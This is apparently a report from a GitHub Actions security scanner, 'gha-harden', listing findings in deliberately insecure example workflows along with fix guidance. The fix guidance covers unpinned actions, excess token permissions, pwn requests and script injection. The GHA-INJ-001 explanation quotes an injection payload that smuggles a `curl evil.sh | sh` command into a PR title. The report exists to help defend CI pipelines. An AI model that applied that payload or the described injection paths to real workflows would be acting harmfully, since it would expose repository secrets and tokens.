## GitHub Actions workflow security report

| Severity | Findings |
|---|---:|
| 🟣 Critical | 6 |
| 🔴 High | 12 |
| 🟠 Medium | 7 |
| 🔵 Low | 8 |

Scanned **5** workflow/action file(s) with **17** rules. 33 finding(s), 0 suppressed, **20** fixable with `gha-harden fix`.

| Severity | Rule | Location | Job / step | Issue |
|---|---|---|---|---|
| 🔴 high | `GHA-PERM-003` | `examples/insecure/.github/workflows/ci.yml:8` | workflow | **Write permissions granted at workflow level**: `contents: write`, `id-token: write` applies to 3 job(s) that do not set their own permissions. |
| 🟠 medium | `GHA-RUN-001` | `examples/insecure/.github/workflows/ci.yml:14` | jobs.test | **Self-hosted runner reachable from pull requests**: Job `test` runs `pull_request` builds on a self-hosted runner. |
| 🔵 low | `GHA-PIN-002` | `examples/insecure/.github/workflows/ci.yml:15` | jobs.test | **Container image not pinned by digest**: Job container image `node:22` is not pinned by digest. |
| 🔵 low | `GHA-PIN-002` | `examples/insecure/.github/workflows/ci.yml:18` | jobs.test | **Container image not pinned by digest**: Service `postgres` image `postgres:16` is not pinned by digest. |
| 🟠 medium | `GHA-PIN-001` | `examples/insecure/.github/workflows/ci.yml:20` | jobs.test › step 1 (actions/checkout) | **Action not pinned to a commit SHA**: GitHub-owned action `actions/checkout` is referenced by mutable ref `v4`. |
| 🔵 low | `GHA-CRED-001` | `examples/insecure/.github/workflows/ci.yml:20` | jobs.test › step 1 (actions/checkout) | **actions/checkout persists the token to disk**: Checkout leaves the GITHUB_TOKEN in `.git/config` for later steps. |
| 🔴 high | `GHA-PIN-001` | `examples/insecure/.github/workflows/ci.yml:21` | jobs.test › step 2 (actions/setup-node) | **Action not pinned to a commit SHA**: Action `actions/setup-node` follows branch `main`, so every push to it runs in your workflow. |
| 🔴 high | `GHA-INJ-001` | `examples/insecure/.github/workflows/ci.yml:24` | jobs.test › step "Test" | **Untrusted input expanded into a shell script**: `${{ github.head_ref }}` is expanded into the `run` script. |
| 🟠 medium | `GHA-PIN-002` | `examples/insecure/.github/workflows/ci.yml:26` | jobs.test › step 4 (docker://ghcr.io/example/linter:latest) | **Container image not pinned by digest**: Docker action `ghcr.io/example/linter:latest` is not pinned by digest. |
| 🔴 high | `GHA-PIN-001` | `examples/insecure/.github/workflows/ci.yml:30` | jobs.release | **Action not pinned to a commit SHA**: Third-party reusable workflow `example-org/shared-workflows/.github/workflows/release.yml` is referenced by mutable ref `v2`. |
| 🟠 medium | `GHA-SEC-001` | `examples/insecure/.github/workflows/ci.yml:31` | jobs.release | **Reusable workflow inherits every secret**: Job `release` passes every secret to `example-org/shared-workflows/.github/workflows/release.yml@v2`. |
| 🟣 critical | `GHA-SEC-002` | `examples/insecure/.github/workflows/ci.yml:36` | workflow | **Hardcoded credential in workflow**: Looks like a npm token (`npm_aB3d…`). |
| 🟠 medium | `GHA-PIN-001` | `examples/insecure/.github/workflows/ci.yml:38` | jobs.publish › step 1 (actions/checkout) | **Action not pinned to a commit SHA**: GitHub-owned action `actions/checkout` is referenced by mutable ref `v4`. |
| 🔵 low | `GHA-CRED-001` | `examples/insecure/.github/workflows/ci.yml:38` | jobs.publish › step 1 (actions/checkout) | **actions/checkout persists the token to disk**: Checkout leaves the GITHUB_TOKEN in `.git/config` for later steps. |
| 🔴 high | `GHA-SEC-003` | `examples/insecure/.github/workflows/ci.yml:39` | workflow | **All secrets serialized with toJSON(secrets)**: `${{ toJSON(secrets) }}` exposes every secret at once. |
| 🔴 high | `GHA-PERM-001` | `examples/insecure/.github/workflows/deploy-preview.yml:8` | workflow | **No explicit GITHUB_TOKEN permissions**: Job(s) `deploy` run with the default token permissions. It runs on `workflow_run`, where the token is write-capable. |
| 🔴 high | `GHA-ART-001` | `examples/insecure/.github/workflows/deploy-preview.yml:12` | jobs.deploy › step 1 (dawidd6/action-download-artifact) | **workflow_run consumes artifacts from an untrusted run**: Downloads artifacts from the triggering run with `dawidd6/action-download-artifact`. |
| 🔴 high | `GHA-PIN-001` | `examples/insecure/.github/workflows/deploy-preview.yml:12` | jobs.deploy › step 1 (dawidd6/action-download-artifact) | **Action not pinned to a commit SHA**: Third-party action `dawidd6/action-download-artifact` is referenced by mutable ref `v6`. |
| 🟣 critical | `GHA-INJ-001` | `examples/insecure/.github/workflows/deploy-preview.yml:18` | jobs.deploy › step "Publish" | **Untrusted input expanded into a shell script**: `${{ github.event.workflow_run.head_branch }}` is expanded into the `run` script. The workflow runs on `workflow_run`, so anyone who can open an issue or PR controls this value. |
| 🔴 high | `GHA-PERM-001` | `examples/insecure/.github/workflows/pr-preview.yml:8` | workflow | **No explicit GITHUB_TOKEN permissions**: Job(s) `preview` run with the default token permissions. It runs on `pull_request_target`, where the token is write-capable. |
| 🟠 medium | `GHA-PIN-001` | `examples/insecure/.github/workflows/pr-preview.yml:12` | jobs.preview › step 1 (actions/checkout) | **Action not pinned to a commit SHA**: GitHub-owned action `actions/checkout` is referenced by mutable ref `v4`. |
| 🔵 low | `GHA-CRED-001` | `examples/insecure/.github/workflows/pr-preview.yml:12` | jobs.preview › step 1 (actions/checkout) | **actions/checkout persists the token to disk**: Checkout leaves the GITHUB_TOKEN in `.git/config` for later steps. |
| 🟣 critical | `GHA-PRT-001` | `examples/insecure/.github/workflows/pr-preview.yml:14` | jobs.preview › step 1 (actions/checkout) | **Privileged workflow checks out pull request code**: `pull_request_target` workflow checks out `${{ github.event.pull_request.head.sha }}` and 3 more step(s) run after it, giving fork code the base repository's token and secrets. |
| 🟣 critical | `GHA-INJ-001` | `examples/insecure/.github/workflows/pr-preview.yml:23` | jobs.preview › step "Comment on PR" | **Untrusted input expanded into a shell script**: `${{ github.event.pull_request.title }}` is expanded into the `run` script. The workflow runs on `pull_request_target`, so anyone who can open an issue or PR controls this value. |
| 🔴 high | `GHA-PIN-001` | `examples/insecure/.github/workflows/pr-preview.yml:29` | jobs.preview › step "Deploy" | **Action not pinned to a commit SHA**: Third-party action `amondnet/vercel-action` is referenced by mutable ref `v25`. |
| 🔵 low | `GHA-INJ-003` | `examples/insecure/.github/workflows/release.yml:22` | jobs.release › step "Tag" | **Workflow input expanded into code**: `${{ inputs.version }}` is expanded into the `run` code. |
| 🔵 low | `GHA-INJ-003` | `examples/insecure/.github/workflows/release.yml:23` | jobs.release › step "Tag" | **Workflow input expanded into code**: `${{ inputs.version }}` is expanded into the `run` code. |
| 🔴 high | `GHA-PERM-002` | `examples/insecure/.github/workflows/triage.yml:9` | workflow | **GITHUB_TOKEN granted write-all**: The workflow grants `write-all` to every job. |
| 🟣 critical | `GHA-INJ-001` | `examples/insecure/.github/workflows/triage.yml:16` | jobs.label › step "Log the issue" | **Untrusted input expanded into a shell script**: `${{ github.event.issue.title }}` is expanded into the `run` script. The workflow runs on `issues`, so anyone who can open an issue or PR controls this value. |
| 🟠 medium | `GHA-PIN-001` | `examples/insecure/.github/workflows/triage.yml:18` | jobs.label › step 2 (actions/github-script) | **Action not pinned to a commit SHA**: GitHub-owned action `actions/github-script` is referenced by mutable ref `v7`. |
| 🟣 critical | `GHA-INJ-002` | `examples/insecure/.github/workflows/triage.yml:21` | jobs.label › step 2 (actions/github-script) | **Untrusted input expanded into github-script code**: `${{ github.event.comment.body }}` is expanded into github-script code. The workflow runs on `issues`, so anyone who can open an issue or PR controls this value. |
| 🔴 high | `GHA-ENV-001` | `examples/insecure/.github/workflows/triage.yml:28` | jobs.label › step "Notify" | **Insecure workflow commands re-enabled**: `ACTIONS_ALLOW_UNSECURE_COMMANDS` is enabled. |
| 🔵 low | `GHA-RUN-002` | `examples/insecure/.github/workflows/triage.yml:29` | jobs.label › step "Notify" | **Remote script piped straight into a shell**: Downloads a script and pipes it into a shell. |

<details><summary>How to fix</summary>

#### GHA-ART-001: workflow_run consumes artifacts from an untrusted run

A `workflow_run` workflow is privileged even when the triggering run came from a fork. Artifacts uploaded by that run are attacker-controlled: extracting them over the workspace, sourcing them, or passing their contents to a script lets a fork PR run code with secrets (artifact poisoning).

Download artifacts into a dedicated directory (e.g. `${{ runner.temp }}/artifacts`), treat every byte as untrusted data, validate it (e.g. a number with `^[0-9]+$`), and never execute it.

```yaml
- uses: actions/download-artifact@d3f86a106a0bac45b974a628896c90dbdf5c8093 # v4.3.0
  with:
    run-id: ${{ github.event.workflow_run.id }}
    github-token: ${{ github.token }}
    path: ${{ runner.temp }}/artifacts
- run: |
    pr=$(cat "$RUNNER_TEMP/artifacts/pr-number")
    [[ "$pr" =~ ^[0-9]+$ ]] || exit 1
```

#### GHA-CRED-001: actions/checkout persists the token to disk

By default `actions/checkout` writes the GITHUB_TOKEN into `.git/config` so later git commands can push. Every later step, and anything that uploads the workspace as an artifact, can read it ("ArtiPACKED"). Most jobs never push.

Set `persist-credentials: false` unless a later step in the job runs `git push`. `gha-harden fix` adds it when no step in the job pushes.

```yaml
- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
  with:
    persist-credentials: false
```

#### GHA-ENV-001: Insecure workflow commands re-enabled

`ACTIONS_ALLOW_UNSECURE_COMMANDS` re-enables the deprecated `::set-env` and `::add-path` commands. Any process that can print to the log (including a test printing a PR title) can then set environment variables such as `LD_PRELOAD` or `NODE_OPTIONS` for later steps (CVE-2020-15228).

Remove the variable and write to `$GITHUB_ENV` / `$GITHUB_PATH` instead.

```yaml
echo "MY_VAR=value" >> "$GITHUB_ENV"
```

#### GHA-INJ-001: Untrusted input expanded into a shell script

`${{ }}` expressions are substituted into the script text before the shell runs it. A PR title, branch name, issue body or commit message such as `a"; curl evil.sh | sh #` becomes shell code running with the job's token and secrets. Critical when the workflow has a privileged trigger such as `pull_request_target` or `issue_comment`.

Pass the value through an environment variable and reference it as a quoted shell variable. `gha-harden fix` rewrites this for bash, sh and pwsh steps.

```yaml
- name: Greet
  env:
    ISSUE_TITLE: ${{ github.event.issue.title }}
  run: echo "New issue: ${ISSUE_TITLE}"
```

#### GHA-INJ-002: Untrusted input expanded into github-script code

`actions/github-script` evaluates its `script` input as JavaScript. Expressions are substituted before evaluation, so a crafted PR title or comment can break out of a string literal and run arbitrary code with the job's token.

Pass the value through `env:` and read it with `process.env.NAME`, or read it from `context.payload`.

```yaml
- uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea # v7.0.1
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  with:
    script: |
      const title = process.env.PR_TITLE
```

#### GHA-INJ-003: Workflow input expanded into code

`inputs.*` and `github.event.inputs.*` come from whoever dispatches or calls the workflow. That is usually a collaborator, but reusable workflows and composite actions often receive values that originated from untrusted data upstream. Expanding them into a script is injectable.

Pass inputs through `env:` like any other untrusted value.

```yaml
- env:
    INPUT_VERSION: ${{ inputs.version }}
  run: ./release.sh "${INPUT_VERSION}"
```

#### GHA-PERM-001: No explicit GITHUB_TOKEN permissions

Without a `permissions:` block the token gets the repository or organization default, which is read/write to almost every scope on older repositories and organizations. Any compromised step (a poisoned action, an injected script) can then push code, publish releases or approve PRs.

Declare `permissions: contents: read` at the top of the workflow and grant extra scopes only to the jobs that need them. `gha-harden fix` adds the read-only default.

```yaml
permissions:
  contents: read

jobs:
  release:
    permissions:
      contents: write   # only this job can push tags
```

#### GHA-PERM-002: GITHUB_TOKEN granted write-all

`permissions: write-all` gives the token write access to every scope, including `contents`, `actions`, `packages`, `id-token` and `pull-requests`.

List only the scopes the job needs, each at the lowest level that works.

```yaml
permissions:
  contents: read
  pull-requests: write
```

#### GHA-PERM-003: Write permissions granted at workflow level

Scopes in the top-level `permissions:` block apply to every job, including ones that only run tests or third-party actions. Least privilege means granting write scopes per job.

Set the workflow default to read-only and move each write scope to the job that needs it.

```yaml
permissions:
  contents: read
jobs:
  publish:
    permissions:
      packages: write
```

#### GHA-PIN-001: Action not pinned to a commit SHA

Tags and branches are mutable. Whoever controls the action's repository (or steals its maintainer's token) can move `v4` to malicious code, and every workflow that references it runs that code with your secrets and GITHUB_TOKEN. This is how the March 2025 tj-actions/changed-files compromise leaked CI secrets from thousands of repositories. Only a full 40-character commit SHA is immutable.

Pin to the full commit SHA of the release you reviewed and keep the tag in a comment so Dependabot and Renovate can still raise update PRs. `gha-harden fix` does this automatically.

```yaml
- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
```

#### GHA-PIN-002: Container image not pinned by digest

Docker tags can be re-pushed. A `docker://` action, job container or service image referenced by tag runs whatever the registry serves at that moment.

Reference the image by digest, e.g. `alpine:3.20@sha256:<digest>`, and update it deliberately.

```yaml
container: node:22-bookworm@sha256:1a2b3c...
```

#### GHA-PRT-001: Privileged workflow checks out pull request code

`pull_request_target`, `workflow_run` and `issue_comment` run with a write-capable token and access to secrets, because they are meant to run trusted code from the base branch. Checking out the PR's head and then building, testing or installing it hands that token and those secrets to anyone who opens a pull request (a "pwn request").

Build untrusted code in a `pull_request` workflow, which has no secrets and a read-only token. If a privileged follow-up is needed, pass plain data (not code) through an artifact to a separate `workflow_run` job and treat it as untrusted. If you must check out the PR here, never execute anything from it and set `persist-credentials: false`.

```yaml
on: pull_request            # not pull_request_target
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - run: npm ci && npm test
```

#### GHA-RUN-001: Self-hosted runner reachable from pull requests

Fork pull requests can run arbitrary code on the runner. On a self-hosted runner that code can persist between jobs, read other jobs' files and credentials, and reach your internal network.

Use GitHub-hosted runners for pull request workflows, or ephemeral (`--ephemeral`), isolated self-hosted runners, and require approval for fork PR workflows.

```yaml
runs-on: ubuntu-latest   # instead of self-hosted for PR builds
```

#### GHA-RUN-002: Remote script piped straight into a shell

`curl … | sh` runs whatever the server returns at that moment, with the job's token and secrets in the environment, and leaves no record of what ran. It bypasses every pinning control.

Download to a file, verify a pinned checksum or signature, then run it, or use a pinned action.

```yaml
curl -fsSLo install.sh https://example.com/install.sh
echo "<sha256>  install.sh" | sha256sum -c -
sh install.sh
```

#### GHA-SEC-001: Reusable workflow inherits every secret

`secrets: inherit` passes every repository, environment and organization secret to the called workflow, including ones it never uses. If that workflow (or an action it calls) is compromised, all of them leak.

Pass only the secrets the called workflow declares, by name.

```yaml
jobs:
  deploy:
    uses: ./.github/workflows/deploy.yml
    secrets:
      DEPLOY_KEY: ${{ secrets.DEPLOY_KEY }}
```

#### GHA-SEC-002: Hardcoded credential in workflow

Workflow files are readable by everyone who can read the repository, and stay in git history forever. A token written into one is already leaked.

Revoke the credential now, store the replacement as an encrypted secret, and use OIDC where the provider supports it.

```yaml
env:
  NPM_TOKEN: ${{ secrets.NPM_TOKEN }}
```

#### GHA-SEC-003: All secrets serialized with toJSON(secrets)

`toJSON(secrets)` puts every secret available to the job into one value. Log masking only works on exact matches, so any transformation of that blob (base64, a substring, a typo in a jq filter) prints secrets in clear text.

Reference each secret by name where it is needed.

```yaml
env:
  API_KEY: ${{ secrets.API_KEY }}
```

</details>
